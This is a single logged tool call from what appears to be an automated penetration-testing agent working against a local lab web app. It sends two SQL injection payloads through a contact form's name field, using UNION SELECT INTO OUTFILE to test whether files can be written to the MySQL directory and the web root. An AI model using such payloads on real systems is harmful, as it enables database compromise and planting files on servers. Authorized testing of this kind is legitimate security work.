# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 OUTFILE 区分 FILE 权限缺失与 secure_file_priv 限制","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"email":"alice@example.com","fullname":"{{params(p)}}","message":"test message-zz","phone":"1234567890","subject":"Hello","submit":""},"fuzztag":true,"max-body-size":800,"method":"POST","regexp-match":"secure-file-priv|FILE privilege|Fatal error","timeout":20,"url":"http://127.0.0.1:32979/send.php","variables":{"p":["Alice' UNION SELECT 1,2,3,4,5,6 INTO OUTFILE '/var/lib/mysql-files/probe_ok.txt'-- -","Alice' UNION SELECT 1,2,3,4,5,6 INTO OUTFILE '/var/www/html/probe_ok.txt'-- -"]}},"identifier":"file_priv_probe"}
```

